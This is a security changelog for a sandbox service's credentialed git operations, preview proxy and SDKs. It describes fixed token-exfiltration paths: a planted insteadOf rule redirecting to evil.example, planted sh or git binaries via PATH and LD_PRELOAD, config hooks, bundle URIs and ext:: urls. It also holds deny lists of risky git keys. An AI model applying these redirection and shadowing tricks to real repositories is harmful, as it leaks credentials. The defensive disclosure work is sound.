- Migration. (BREAKING) The askpass helper no longer answers for the host alone, only for the bound path. A credentialed call whose git talks to another path of the same host (for example a remote that redirects to another path, or a promisor remote there) now fails to authenticate there. The most common case is a host that redirects a url without `.git` (`https://gitlab.com/acme/r`) to the url with it: pass `remote_url` with the `.git` suffix. Give `remote_url` the url git really requests. A credentialed push or pull whose `path` is a submodule checkout already answered 422 and still does; call it without a credential or run it on the superproject. A pull with `remote_url` and a named remote now deletes `refs/remotes/<remote>/<branch>` before it fetches (it is recreated by the fetch).
- B122 (Low, round 112 git-env review). The Docker driver's kill exec, which stops the command tree after a timeout, an output cap or a closed pty, now runs `/bin/sh` by absolute path (and, when the image has no `/bin/sh` and that start fails, a second try with `sh` looked up through the fixed `PATH` only) with a fixed exec env: `PATH` set to Docker's default (`/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`) and empty `LD_PRELOAD`, `LD_LIBRARY_PATH` and `LD_AUDIT` (`KILL_SHELLS` and `KILL_ENV` in the new `src/sandfort/drivers/docker/kill_env.py`, used by `_kill_blocking` in `src/sandfort/drivers/docker/exec.py`). Before, it started `sh` through the container `PATH` with no env of its own, so a `PATH` or loader name from the image `ENV` or the create env could pick a planted `sh` (or the script's `cat`, `sleep` and `rm`), keep a timed-out credentialed git alive, and run with the sandbox user. The kill script itself is unchanged and no token ever reached that exec. Not covered: a program planted in one of the directories of that fixed `PATH` by a user who may write there (root in the sandbox can) still shadows `cat`, `sleep` or `rm` for the script. Tests: `tests/test_docker_exec_kill_env_b122.py` (the recorded kill `exec_create` call after a timeout, with the request env naming a planted `PATH` and `LD_PRELOAD`, and the pty close path). Checked with `-m docker`: `tests/test_exec_pid_cleanup_r64.py` and `tests/test_pty_pid_cleanup_r64.py`. No API field changed, so the OpenAPI spec is unchanged.
- B50 (Low, round 106 residuals), three parts. (1) `docs/operations.md` ("Preview proxy" paragraph on `X-Accel-*`) names the edge line for a self-hosted nginx in front of the preview host: `proxy_ignore_headers X-Accel-Redirect X-Accel-Expires X-Accel-Limit-Rate X-Accel-Charset;`, without `X-Accel-Buffering`, which the proxy relays as `no` for server-sent events. (2) The proxy now drops an upstream `Set-Cookie` whose name is the token cookie name `__Host-sandfort_preview_token` (trimmed, in any ASCII letter case, also without a value). `is_token_set_cookie` in `src/sandfort/proxy/tokens.py`, applied in `response_headers` (`src/sandfort/proxy/responses.py`). The proxy's own cookie is the only one with that name, so an app's `Set-Cookie` header can no longer plant a token or sign a viewer out with `Max-Age=0`. A nameless cookie (`=__Host-...=x`) is dropped too, since a browser sends its value back as a cookie of that name. Script on the preview host can still set a cookie of that name for a viewer who has none (the proxy's `HttpOnly` cookie cannot be overwritten or cleared by script), which at most logs that viewer out. Other cookies keep their behaviour (`Domain` removed). The same name without the prefix is not dropped. (3) `strip_header_token` (`src/sandfort/proxy/hygiene.py`) now also removes a look-alike token parameter from a header value that holds Go-escaped JSON (`&` written as `\u0026`, as `encoding/json` does) or a doubly encoded URL: `%253F`, `%2526`, `%253B` start a parameter like `%3F`, `%26`, `%3B`, `%253D` is read as `=`, a name character may be percent encoded twice (`%255F`), and the value of a literal parameter also stops at `\u0026`. Other re-encodings (base64, a third round of percent encoding) keep the look-alike, as before, and the query string side (`split_query_token`) is unchanged because a query value is the app's data. `docs/operations.md` states both limits. Tests: `tests/test_proxy_residuals_b50.py`.
- B50 (integration, mutation check). `ascii_lower` in `src/sandfort/proxy/tokens.py` now folds only the ASCII letters of any name (a translate table). Before, a name holding any non-ASCII character was returned unfolded as a whole, so an upstream `Set-Cookie: =__HOST-a=<non-ASCII>` was not seen as `__Host-` prefixed and was relayed. A non-ASCII name still never equals an ASCII one (the Kelvin sign stays as it is). Test: `tests/test_proxy_residuals_b50.py`.
- Migration. An app that sets a cookie named `__Host-sandfort_preview_token` on a preview answer no longer reaches the client with it. Use another cookie name. No API field changed, so the OpenAPI spec is unchanged.
- B112 (Python SDK, pty). `PtySession` and `AsyncPtySession` now raise the `TransportError` for a socket that closes after connect (`send_bytes`, iteration) outside the `except` block, so `__context__` no longer holds the websockets `ConnectionClosed`. The error carries `cause_type` with the websockets class name (`ConnectionClosedError`, or `ConnectionClosedOK` for `send_bytes` after the terminal ended normally).
- B113 (Python SDK). `Client` and `AsyncClient` now refuse an `api_key` with a non-ASCII character (for example a typographic dash from a pasted key) at construction with a `ValueError` that names the problem and never contains the key. Before, the first request failed with `UnicodeEncodeError` from httpx. The CLI already refused such a key (`check_configured_key`).
- B100 (CLI). `login_url.probe_server` and `audit_verify_status.server_public_key` build their `CliError` outside the `except httpx...` block, so the error chain holds no httpx error and request.
- Migration (B113). A key with a non-ASCII character used to fail at the first request and now fails at construction with `ValueError`. Paste the key again as plain ASCII.
- Tests first: `tests/test_sdk_pty_error_chain_b112.py`, `tests/test_sdk_api_key_ascii_b113.py`, `tests/test_cli_error_chain_b100.py`.
- B77 (Low, SDK streams and downloads). The Python SSE decoder is bounded. It now lives in `sdk/python/src/sandfort_sdk/_sse.py` (`process.py` re-exports `SseDecoder` and `SseFrame`, so `from sandfort_sdk.process import SseDecoder` still works): it keeps the unfinished line as a list of byte pieces and scans every chunk once (before, it concatenated and re-split the whole buffer on every chunk, which is quadratic for a long line), and it raises `InvalidResponseError` when one line, or the data of one event without its blank line, passes 8 MiB (`MAX_PENDING_BYTES`, the same cap as the TypeScript SDK). It serves process logs, code contexts and build logs. A decoder that raised drops its buffer.
- B77. The Python audit export stream (`Audit.export_lines` and `export`, sync and async) raises `InvalidResponseError` when the unfinished line passes `MAX_LINE_CHARS` + 1 characters (1 MiB + 1), instead of holding a body without a newline whole.
- B77. Python `fs.read_bytes(path, max_bytes=N)` (sync and async) stops a download once more than `N` bytes arrived, releases the response and raises `InvalidResponseError`; `max_bytes` must be a positive integer (`ValueError` otherwise). Without it nothing changes.
- B77. TypeScript `Fs.downloadFile(path, { maxBytes })` checks `Content-Length` up front and the running total while reading, cancels the body reader and rejects with `InvalidResponseError`; a bad `maxBytes` rejects with `ValidationError` before a request is sent. New `Fs.downloadFileStream(path, options)` is an async generator of chunks (the request is sent on the first read, stopping early or aborting cancels the body, a directory is refused, `maxBytes` applies to the running total). `DownloadOptions` is exported. The per-call `timeoutMs` still bounds the whole transfer, body included.
- B76 (Low, Python SDK half). `save_stream` / `asave_stream`, behind `snapshots.export` and `volumes.export` (`export_snapshot` and the async variants), now write a temporary file `.<name>.<random>.part` in the target's directory (mode 0600), flush and fsync it, and `os.replace` it over the target only after the last byte arrived. A failed or interrupted download removes only the temporary file: a file that was already at the target stays as it was (before, it was truncated and then deleted). A snapshot tar can hold a git token, so the exported file is now 0600 instead of the umask default. The async path no longer closes the file on the event loop.
- (BREAKING) B76. A symlink at the target path is replaced by the new regular file, not written through: before, `export(..., "out.tar")` with `out.tar` a symlink wrote the bytes into the file the link points to; now the link is replaced and that file is untouched. Migration: a script that relied on write-through must pass the real path (`os.path.realpath(path)`) or put the symlinked directory in the path. The exported file also has mode 0600 now, so a reader running as another user needs a `chmod` after the export. A target that exists and is not a regular file (`/dev/null`, `/dev/stdout`, a FIFO from `>(docker load)`) is still written in place, and a directory target fails before the body is read. The CLI half (`snapshot export` and `volume export` refusing an existing `-o` without `--force`) is not part of this round and waits for the owner.
- B77. The audit export stream yields the complete lines of a chunk before it raises on a too long unfinished line. `Fs.downloadFile` too-large errors carry the `x-request-id`. `from sandfort_sdk.process import SseDecoder` is an explicit re-export, so `mypy --strict` accepts it.
- Tests first: `tests/test_sdk_sse_bounds.py`, `tests/test_sdk_fs_max_bytes_b77.py`, `tests/test_sdk_export_atomic.py` and `sdk/typescript/tests/fs-download-bounds.test.ts`.
- B84 (audit client checks, 2026-12-01). An auditor can keep the head of a verified export and check a later export against it in one call, without keeping the earlier file. `verify_export(..., since_head=...)` (Python) and `verifyExport(..., { sinceHead })` (TypeScript) take a `SinceHead` (head row id, entry hash, `signed_at`), a three-value tuple or its JSON. The later export must still hold the event row with that id and hash, its own head must not be dated before the saved one and its head must bind the content, else reason `not_a_continuation` (the reason `previous` already uses, and `since_ok` / `sinceOk` on the result says whether it was checked). A head that binds no content (`require_content_bound=False`, `requireContentBound: false`, `--allow-legacy-head`) never counts as a continuation, because the event lines of such a head are unsigned and the saved row could have been spliced into another history. `since_head` pins the literal id and hash of that one row. It does not bind the bytes of the earlier rows the way `previous` does, so `previous` stays the stronger evidence. `max_age_s` / `maxAgeMs` fails a head signed longer ago as the new reason `stale_head`, right after the other head reasons (a forged, other-org, undated, future-dated or not content-bound head still reports that) and before the file checks. Both options are validated (`ValueError` / `ValidationError` for a malformed saved head or a limit that is not a positive finite number). `sandfort_sdk.verify_head` and the TypeScript `verifyHead` are now wrappers in `audit_since_head.py` / `audit-since-head.ts` that take every argument of the plain function (`expected_org_id` with `ANY_ORG` and the `UnboundOrgWarning`, `require_content_bound`) plus the limit. The `client.audit` facades (sync, async, TypeScript) take both options too. `sandfort_sdk.audit_head.verify_head` is unchanged.
- B84 (CLI). `sandfort audit verify-head --save-head FILE` writes the head of a passing check (row id, entry hash, `signed_at`, org) to `FILE`, replacing it atomically, and writes nothing when the check fails. `--since-head FILE` checks the export against such a file (exit 3 `not_a_continuation`, exit 2 when the file is missing, too large or not a saved head, and when combined with `--head-only`). `--max-age <duration>` takes seconds or a number with `s`, `m`, `h` or `d` and fails an old head as exit 3 `stale_head`, also with `--head-only`. The JSON output carries `continues_since_head` when `--since-head` was used. The reason table keeps its place in `audit_verify_reasons.py` and the flag handling is in `audit_head_state.py`. The saved file has the same keys in the CLI and in both SDKs.
- Docs. `docs/audit-for-reviewers.md` lists the three options, `stale_head` and the example, and says that `--since-head` is the lighter pin: it fails when the saved row is missing, its hash differs, the new head is dated earlier or binds no content, and it does not bind the bytes of earlier rows the way `--previous` does. `site/docs/audit-reviewers.html` is rebuilt by the integrator.
- Migration. Nothing to change: without the new options the checks and their reasons are unchanged. Type level only: a TypeScript caller with an exhaustive `switch` over `HeadReason` or `ExportReason` must handle `"stale_head"` to keep compiling, and code that builds an `ExportVerification` by hand needs the new `sinceOk` field (Python `since_ok` has a default).
- Tests: `tests/test_sdk_audit_since_head.py`, `tests/test_cli_audit_since_head.py` and `sdk/typescript/tests/audit-since-head.test.ts` (continuation, rewritten and older exports, the date, a head without a content binding with a spliced row, trailer lines that name the saved row, the free `verify_head` / `verifyHead` with every option of the plain function, both facades, the CLI flags).
- The `services/` tree in `docs/architecture.md` matches the code (2026-12-01). The tree listed `services/orgs.py` and `services/webhooks.py`, which do not exist, and the phase 4.2 row named `services/{events,webhooks}.py`. Orgs are created only by the admin CLI (`create-org`, `bootstrap`) over `db/repositories/orgs.py`, and quota admin is `QuotaService` in `services/quota.py`, served by `api/routes/orgs.py` (`/v1/org/quota`). Webhook endpoint CRUD is in `api/routes/webhooks.py` and `db/repositories/webhooks.py`. The tree now lists `scim_tokens.py`, `user_admin.py` and the main modules it left out, and the repositories line lists every module. (`docs/architecture.md`, `tests/test_docs_architecture_services_r113.py`)
- The live-check runbook states one VM directory and one sandbox per agent (2026-12-01). New "Live checks" section in `.context/deployment.md`: own VM working directory, own sandbox, token files never shared, no token prefixes in the scratchpad. (`.context/deployment.md`, `tests/test_docs_live_check_rule.py`)
- B102 (docs, integration). The API table in `docs/architecture.md` listed `POST /v1/webhooks/{id}/test`, which no route serves, and left out `GET /v1/webhooks/{id}/deliveries/{did}`. The row is replaced, and `tests/test_docs_architecture_services_r113.py` now checks every `/v1/webhooks` row of the table against `openapi/sandfort.v1.json`.
- B124 (tests) is closed without a change: `tests/test_toolbox_git_egress_b99.py` and `tests/test_quota_lock_order_r112.py` / `tests/test_quota_lock_order_pg_r112.py` from round 112 already fail when either guard is removed.

#### Round 112 (after tag v0.1.0-beta.93, review findings B99, B109, B111, B115, B117 and B118)
- B117 (Medium, round 111 review). Every exec of a credentialed clone, push or pull now sets `PATH` to `/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin` (Docker's default) and `LD_PRELOAD`, `LD_LIBRARY_PATH` and `LD_AUDIT` to empty values in its exec env: the askpass helper install and removal, the remote lookup, the config listing and the git call (`PINNED_EXEC_ENV` in `src/sandfort/toolbox/git_credentials.py`). Before, a `PATH` or loader name from the image `ENV` or the create env chose the driver's `sh` wrapper, `env` and `git` for these execs, also in a sandbox that does not run as root, so a planted `git` ran with the askpass env and a planted `sh` or `cat` received the helper script with the token on stdin. Checked on `alpine/git:latest` (git 2.54.1) as uid 1000: runc looks the exec's first program up through the exec env `PATH`. The checked images keep git in `/usr/bin` (`alpine/git:latest` and the gVisor test rig) or have no git (`python:3.12-slim`, `debian:bookworm-slim`, `alpine:3.22`), and all of them keep `env` in `/usr/bin`. Not covered: the kill exec that the Docker driver starts after a timeout (`_kill_blocking` in `src/sandfort/drivers/docker/exec.py`) still runs `sh` from the container `PATH`, so a planted `sh` can replace the kill script and the timed-out git keeps running. No token reaches that `sh`. It is tracked as a separate backlog item.
- B118 (Low, tests). `tests/test_docker_git_hook_r111.py` now also runs git 2.54.1 against two local busybox `nc` servers in the same `--network none` container: a credentialed clone with `GIT_COMMON_DIR` pointing at a planted config that rewrites and proxies the bound url sends the token only to the bound server, the guard refuses a real listing that sets `fetch.bundleURI`, and without the guard the pinned pull sends the token to the bundle path on the bound host, which is why that key is refused.
- Docs. `docs/security.md` and `site/docs/security.html` ("What the credentialed git call pins" and "What the binding does not cover") describe the fixed `PATH` and loader names, no longer list them as names that still apply, and say that other names glibc reads when it loads code, such as `GCONV_PATH`, are neither set nor cleared. `docs/connect-guide.md` and `site/docs/guide.html` say that a credentialed call looks for git only in those directories.
- Tests: `tests/test_toolbox_git_env_r112.py` (the request env of every credentialed exec, calls without a credential unchanged, a `git` planted on the container `PATH` with real git on the host, and the docs text) and `tests/test_docker_git_env_r112.py` (`-m docker`, the driver's `exec_run` in `alpine/git:latest` as uid 1000 with a planted `sh`, `env` and `git`, and in `debian:bookworm-slim` with `LD_PRELOAD`, `LD_AUDIT` or `LD_LIBRARY_PATH` set in the container env). The request env assertions in `tests/test_toolbox_git.py`, `tests/test_toolbox_git_r58.py` and `tests/test_toolbox_git_config_guard_b69.py` include the pinned names, and `LocalExec` in `tests/git_redteam_support.py` maps the pinned `PATH` (and only that value) to the host `PATH`.
- Migration. An image that has git only outside those directories (for example under `/opt/conda/bin` or in a Nix profile) now gets 409 `CONFLICT` with `error.details.reason` `git_missing` for a credentialed clone, push or pull, and for the remote lookup that `remote_url` adds to a call without a credential. Other calls without a credential still use the image `PATH`. No API field changed, so the OpenAPI spec is unchanged.
- B99 (git toolbox, egress). A credentialed clone, push or pull on a sandbox with an `egress_allowlist` now goes through the sandbox's own egress proxy. Before, the `-c http.proxy=` pin made git ignore the sandbox's `https_proxy`, so the call tried a direct connection, which an allowlisted sandbox does not have, and the allowlist never saw it. On such a sandbox the pin is now left out and the git exec gets the proxy variables the server stored for the sandbox (`egress_proxy_env` in `src/sandfort/toolbox/git_hardening.py`). The proxy credential is redacted from git output like the token. Other sandboxes keep the empty pin. An `http://` remote on an allowlisted sandbox fails at the egress proxy with 405, because the proxy accepts only `CONNECT`. The API answers 409 `CONFLICT` (`operation_failed`) and the 405 shows in git's error text. Tests: `tests/test_toolbox_git_egress_b99.py` and `tests/test_docker_git_egress_b99.py` (`-m docker`, git in `alpine/git:latest` against a local CONNECT stub that answers like the egress proxy: clone through it, 403 for a host outside the list, nothing reaches it with the old pin, skips without a daemon or the image). No API field changed, so the OpenAPI spec is unchanged.
- B109 (git toolbox, refs). A push or pull that carries `remote_url` must now name `branch`, a plain branch name, and git gets explicit refspecs. Before, git ran against the url and had no fetch refspec for it, so a pull without `branch` merged the remote's default branch, a push without `branch` sent whatever the repository's `push.default` picked (with `matching` every branch), and neither moved `refs/remotes/<remote>/*`, so `git/status` said `ahead 1` after a successful push. Now a push sends `refs/heads/<branch>:refs/heads/<branch>` and, after the askpass helper is removed, the server runs `git update-ref --no-deref refs/remotes/<remote>/<branch> refs/heads/<branch>` with the pinned listing env, so `git/status` counts against the pushed commit and a planted symbolic ref at that name is replaced, not followed. A pull fetches `+refs/heads/<branch>:refs/remotes/<remote>/<branch>` and merges it into the current branch, or rebases onto it when the repository sets `pull.rebase`. A failed tracking update after a successful push answers 409 `CONFLICT` with reason `operation_failed` and a message that starts `git update-ref failed`. A remote given as a url has no tracking ref (push `refs/heads/<branch>:refs/heads/<branch>`, pull `refs/heads/<branch>`). `remote_url` without `branch` answers 422 with `details.field` `branch` before the audit row and before any exec. A `branch` that is a refspec, a full ref, `HEAD`, `@` or no valid ref name (`HEAD:main`, `+main`, `refs/heads/main`, `a..b`, `x.lock`) answers 422 with field `branch`, and a `remote` that is no ref name and no url answers 422 with field `remote`. Repository `push.followTags` and `push.pushOption` still add annotated tags and push options to a push and are not changed in this round. `SyncTarget` and `check_arg` moved from `src/sandfort/toolbox/git.py` into the new `src/sandfort/toolbox/git_refs.py`, and `git.py` is shorter than before.
- API text. The `branch` field of the push and pull requests and the push and pull route descriptions in `openapi/sandfort.v1.json` (regenerated with `python -m sandfort.api.openapi`), the Python SDK git module docstring and the `GitSyncOptions` docs of the TypeScript SDK state the rule. `site/docs/openapi.json` and `site/docs/security.html` are regenerated.
- Tests first: `tests/test_toolbox_git_refs_r112.py` (real git on the host for status after a push and a pull, a planted tracking symref, and the 422 before any exec, plus scripted argv, order and env) and `tests/test_git_refs_units_r112.py` (name checks, refspecs, the tracking update argv and the line caps). The existing git tests now send `branch` with `remote_url` and expect the refspecs and the `update-ref` exec. `test_a_credentialed_pull_of_a_signed_tag_name_fetches_no_tag_and_runs_no_gpg` (renamed) now expects 409, because `branch` names a branch and the tag is not fetched.
- Docs. `docs/security.md` has a new bullet "With `remote_url` the refs are explicit". It says that the tracking ref serves `git/status` and is not a boundary, because code in the sandbox can rewrite `refs/remotes/*`.
- Migration. A push or pull with `remote_url` and no `branch` now answers 422 `UNPROCESSABLE` with `details.field` `branch`, with or without a credential. Add `branch` to those calls. A push or pull with `remote_url` that names a tag through `branch` now answers 409, because `branch` is looked up under `refs/heads/` only. A `branch` that is a refspec or a full ref (`HEAD:main`, `src:dst`, `+main`, `refs/heads/x`, `HEAD:refs/for/main`) now answers 422 with `remote_url`, so a credentialed push from a detached HEAD or to another remote branch name (for example Gerrit `refs/for/*`) is not available on a call with `remote_url`. Calls without `remote_url` are unchanged and still hand git the remote name and the branch as given. B97 (credentialed fetch with an uncredentialed merge) stays open and builds on these refspecs.
- B111 (round 110 review). `PUT /v1/org/quota` (`QuotaService.set_limits`) and the host command `set-quota` now take the quota lock (`lock_quota`) before they write the quota row. They used to update the quota row first and lock the org row afterwards for the audit chain, against the Postgres lock order in `src/sandfort/db/locking.py` (org row, then quota row). A sandbox create in the same org could then deadlock with them on Postgres and one side was aborted (a 500, or a traceback from `set-quota`). SQLite is unchanged. New tests: `tests/test_quota_lock_order_r112.py` and the Postgres race in `tests/test_quota_lock_order_pg_r112.py`.
- B115 (round 110 review). A sandbox create that mounts the same volume more than once now answers 422 `UNPROCESSABLE` with the message `a volume can be mounted only once per sandbox` and the repeated ids, sorted, in `details.volume_ids`. Before this change the API answered 201 and listed every mount, but the Docker driver builds its volume binds keyed by the volume name (`build_host_config` in `src/sandfort/drivers/docker/hardening.py`), so only the last mount of that volume existed in the container and writes to the other path landed in the container's own filesystem. The check runs in `validate_mount_requests` (`src/sandfort/services/volumes.py`) after the repeated-path check, so a create that repeats both the volume and the path still answers with `details.mount_paths`. Nothing is stored and no driver call is made for a refused create. Different volumes at different paths are unchanged, and so is one volume mounted by several sandboxes.
- Docs. "Volumes" in `docs/connect-guide.md` and in the pilot guide names the rule, and the list of `UNPROCESSABLE` details keys names `volume_ids`. No API field changed, so the OpenAPI spec is unchanged.
- Tests first in `tests/test_volume_mount_dup_b115.py` (the service rule, the 422 over HTTP on the fake driver with nothing created, two volumes at two paths still 201, and the guide sentences).
- Migration. A create that named one volume twice now gets 422. Mount the volume once and reach the second location through a subdirectory or a symlink inside the sandbox. A sandbox created before this change with such a mount is not changed: its container still holds only the last mount of that volume, and a recreate binds the same.

#### Round 111 (after tag v0.1.0-beta.92, git credential binding review findings B106 to B108)
- B106 (High, round 110 review). A credentialed push or pull now answers 422 `UNPROCESSABLE` when the repository's own git config sets any key under `hook.`. Config-based hooks (`hook.<name>.command` with `hook.<name>.event`, git 2.54 and newer) run a program during a pull, and the `core.hooksPath=/dev/null` pin covers file hooks only, so a planted config hook ran with the askpass helper in reach. `hook` is added to `REFUSED_SECTIONS` in `src/sandfort/toolbox/git_config_guard.py`. Reproduced on git 2.54.1 in `alpine/git:latest`, not on git 2.47.2 or 2.39.5.
- B107 (Medium, round 110 review). `fetch.bundleURI` and every key under `bundle.` in the repository config are now refused the same way. With `fetch.bundleURI` git fetches a bundle before the pull from a path of the sandbox's choice on the bound host, and the helper is bound to the host and not the path, so the token went to that path. A new pin `-c transfer.bundleURI=false` stops git from following a bundle uri that the server advertises. Checked on git 2.54.1: the pin does not stop `fetch.bundleURI` from the repository config, which is why that key is refused.
- B108 (High, round 110 review). The `env -u` prefix of every credentialed exec now also removes `GIT_DIR`, `GIT_WORK_TREE`, `GIT_COMMON_DIR`, `GIT_OBJECT_DIRECTORY`, `GIT_ALTERNATE_OBJECT_DIRECTORIES`, `GIT_INDEX_FILE`, `GIT_NAMESPACE`, `GIT_CEILING_DIRECTORIES` and `GIT_DISCOVERY_ACROSS_FILESYSTEM`. With `GIT_COMMON_DIR` set in the image `ENV` or the create env, a credentialed clone on git 2.54.1 read `<common>/config` of a repository the sandbox picked: a url-scoped `http.<url>.proxy` beat the `http.proxy=` pin, `url.*.insteadOf` sent the token to another path, and config hooks ran. The service sets none of these names itself, it names the repository with `-C`.
- The refusal message names hook and bundle settings. The answer still names no key or value.
- Docs. `docs/security.md` (the url binding, the pins and the "does not cover" items) and `site/docs/security.html` list the new keys, the new pin and the cleared names. `GIT_SSL_CAINFO` and `GIT_SSL_CAPATH` stay listed as names that are not cleared.
- Tests: `tests/test_toolbox_git_r111.py` (guard keys, cleared names, the bundle pin, and real git on the host for `GIT_COMMON_DIR`, `GIT_DIR`, `GIT_WORK_TREE` and `GIT_INDEX_FILE`) and `tests/test_docker_git_hook_r111.py` (`-m docker`, git 2.54 in `alpine/git:latest` with `--network none`: a config hook runs although the hooks path is pinned, the guard refuses the listing, and `GIT_COMMON_DIR` is not read under the prefix). The docker test skips without a daemon or without the image locally.
- Migration. A credentialed push or pull on a repository whose config has a `hook.*`, `bundle.*` or `fetch.bundleURI` key now gets 422. Remove the key or call without a credential. `GIT_DIR` and the other repo-locating names in the sandbox env no longer apply to credentialed calls. No API field changed, so the OpenAPI spec is unchanged.
- B114 (docs, `@sandfort/sdk`). The TypeScript SDK README ("Git credentials") and the `remoteUrl` JSDoc in `sdk/typescript/src/git.ts` no longer say that code in the sandbox cannot redirect the token. They now follow `docs/security.md`, without listing keys: the server refuses a remote with another scheme, host or path and repository config keys that can redirect the credential or run a program (`filter.*` is not refused), runs git against `remoteUrl` without recursing into submodules, and any credential handed to a sandbox is disclosed to the code running there. `tests/test_git_binding_texts_r110.py` now checks both files for the old claim.
- B110 (docs). "Replacing a webhook secret" in `docs/governance.md` now tells the operator to read every page of `GET /v1/webhooks/{old}/deliveries?state=pending`, following `meta.next_cursor` with the same `state` filter until it is `null`. The route scans at most 1000 rows per request, so a page can be empty while a pending delivery exists, and deleting the old endpoint then would lose it. Pinned in `tests/test_client_docs_r110.py`. `site/docs/governance.html` is rebuilt.

#### Round 110 (after tag v0.1.0-beta.92)
- B68 (Medium, client report 2026-11-29). The askpass helper for a credentialed clone, push or pull now answers only git's exact password prompt: `Password for '<scheme>://<host>': `, the same prompt with the credential's username, and for a clone also the same prompt with the username written in the clone url. Every case pattern in the script is fully quoted and has no wildcard (`render_askpass` in `src/sandfort/toolbox/git_credentials.py`). Before this change the userinfo arm matched with a glob. A planted `url.https://a%40github.com%27@evil.example/.insteadOf` rule then made git ask "Password for 'https://a@github.com'@evil.example': " and the helper answered it. `require_same_target` now also compares the url path, exactly and case-sensitively, with no `.git` or trailing-slash normalization. Scheme and host still compare without regard to case. The 422 message is now "the repository's remote url does not match remote_url (scheme, host and path must be equal)" and still never echoes the resolved url. Tests first in `tests/test_toolbox_git_askpass_b68.py`, `tests/test_toolbox_git_r58.py` and `tests/test_toolbox_git.py`. They include a real-git probe that skips without git: origin `https://GitHub.com/acme/r.git` passes the remote check, the planted rule rewrites the bound url to `evil.example`, and `git credential fill` no longer gets the token (it printed `password=<token>` before the change).
- B69 (Medium, client report 2026-11-29). After the remote check and before any helper exists, a credentialed push or pull now lists the repository's own git config with `git config --list --no-includes -z`, with no `-c` options and with the null global and system config. It answers 422 `UNPROCESSABLE` with field `remote_url` when the listing sets a key under `url.`, `http.`, `protocol.`, `credential.`, `include.` or `includeIf.`, or sets `core.askPass`, `core.gitProxy`, `core.sshCommand`, `core.worktree`, a merge driver, or a remote's `proxy`, `receivepack` or `uploadpack`. It also answers 422 when the listing was cut by the 1 MiB output cap. The answer never names the key or its value. Command-line `-c http.proxy=` and `-c http.sslVerify=true` do not beat url-scoped keys such as `http.https://github.com/.proxy`, so before this change such a key could route the token through another proxy with TLS checks off. The check lives in the new module `src/sandfort/toolbox/git_config_guard.py`. A failed listing answers 409 `CONFLICT` with reason `operation_failed` and installs no helper. No audit action is added: a refusal leaves the intent row `toolbox.git.push` or `toolbox.git.pull` and a `request.denied` row with status 422, and neither row holds the refused value. Clone and uncredentialed push and pull run no listing.
- The same check refuses every `remote.<name>.*` key whose name contains `:`. Git looks a url argument up as a configured remote name first, so before this change a planted `remote.<remote_url>.url` sent a credentialed pull or push to another path on the same host while the remote check passed. Git itself does not accept such remote names, so ordinary repositories are not affected. Names with `/`, such as `team/fork`, are valid in git and still pass.
- A credentialed push or pull now runs with `--no-recurse-submodules`. The config check does not list a submodule's own config. Before this change, with `fetch.recurseSubmodules`, `submodule.recurse` or `push.recurseSubmodules` set in the superproject, git fetched or pushed inside each submodule with that submodule's config, and a url-scoped proxy planted there received the token. Tests first in `tests/test_toolbox_git_bypass_r110.py`. Two real-git probes against local http servers run the exact argv the server sends, and they skip without git. With the flag the planted proxy gets no request. With the flag removed, the same run hands it the token.
- Every credentialed clone, push and pull now also passes `-c protocol.allow=never` and `-c protocol.https.allow=always`, plus `protocol.http.allow=always` when the url is http, and `never` for `ext`, `file`, `ssh` and `git`. Before this change a repository-local `protocol.ext.allow=always` was honored, so an `ext::` url could run a command during the credentialed exec. A real-git test shows that the command-line pins win over a local allow.
- Docs. In `docs/security.md` the bullet "Push and pull are bound to the caller's host" is replaced by "Push and pull are bound to the caller's url". It describes the path comparison, the config check including remote names that contain `:`, the transport pins, `--no-recurse-submodules` and the exact prompt match. A new bullet says that the binding does not hold against code that runs during the call, and that `filter.*` is not refused because Git LFS repositories set it. The `remote_url` field description, the push and pull route descriptions, the `toolbox.git` and `toolbox.git_config_guard` module docstrings and the Python SDK `git` module docstring now say the same. `openapi/sandfort.v1.json` is regenerated.
- Migration. Credentialed push and pull now answer 422 when the repository's remote path differs from `remote_url`. Before, only scheme and host were compared, and a difference in a `.git` suffix or a trailing slash now counts too. They also answer 422 when the repository's own git config sets one of the refused keys, for example a local `http.postBuffer` or a `credential.*` key. Remove the key or run the call without a credential. Credentialed push and pull no longer fetch, update or push submodules, even when the repository config turns recursion on. Run `git submodule update` through exec when you need it. Credentialed clone, push and pull allow only the http(s) transport of the target. A password prompt that git words differently, for example with the path that `credential.useHttpPath` adds, is no longer answered and the call fails with 409.
- Git config isolation, red-team fixes (B68, B69). A second round of fixes after a red-team pass over the two changes above:
  - A credentialed push or pull is now also refused with 422 when the repository's own git config sets any key under `gpg.`, or sets `core.alternateRefsCommand`, `pull.twohead`, `pull.octopus`, a branch's `mergeOptions` or a remote's `vcs`. Before, a planted `core.alternateRefsCommand` with an alternates file, or `commit.gpgSign` with `gpg.program`, ran a program during the call that asked the askpass helper for the token. A strategy name in `pull.twohead` or `-s <name>` in `mergeOptions` ran `git-merge-<name>` from `PATH`. The answer still does not name the key.
  - Every git exec of a credentialed clone, push or pull, and the remote lookup and config listing before a push or pull, now runs as `env -u GIT_CONFIG -u GIT_CONFIG_COUNT -u GIT_CONFIG_PARAMETERS -u GIT_EXEC_PATH -u GIT_TEMPLATE_DIR -u GIT_ALLOW_PROTOCOL -u GIT_SSL_NO_VERIFY -u GIT_TRACE_REDACT git ...`. `GIT_CONFIG` in the container env no longer hides the repository config from the listing. Config passed through the environment no longer proxies a credentialed clone. `GIT_EXEC_PATH` no longer replaces git's http helper.
  - New command-line pins on every credentialed exec: `core.alternateRefsCommand=` empty, commit, tag and push signing off, `merge.verifySignatures=false`, `gpg.program`, `gpg.openpgp.program`, `gpg.x509.program` and `gpg.ssh.program` set to `/dev/null`, `gc.auto=0` and `maintenance.auto=false`. No `gpg` runs, including one planted on `PATH` when a signed tag is merged. No automatic maintenance runs while the helper exists.
  - The hooks pin is now `core.hooksPath=/dev/null`. The old value `/nonexistent/sandfort-no-hooks` was a path a root sandbox could create, and a hook planted there ran during a credentialed pull.
  - `GIT_EDITOR` and `GIT_SEQUENCE_EDITOR` are set to `:` on credentialed execs. A pull with `pull.rebase=interactive` and a planted `sequence.editor`, `core.editor` or `GIT_SEQUENCE_EDITOR` ran that editor with the helper in reach. It now runs none.
  - A credentialed clone passes `--template=`. Before, it copied the template dir's `config` into the new repository and honored a url-scoped proxy in it. A root sandbox can write the default template dir, and `GIT_TEMPLATE_DIR` can point elsewhere.
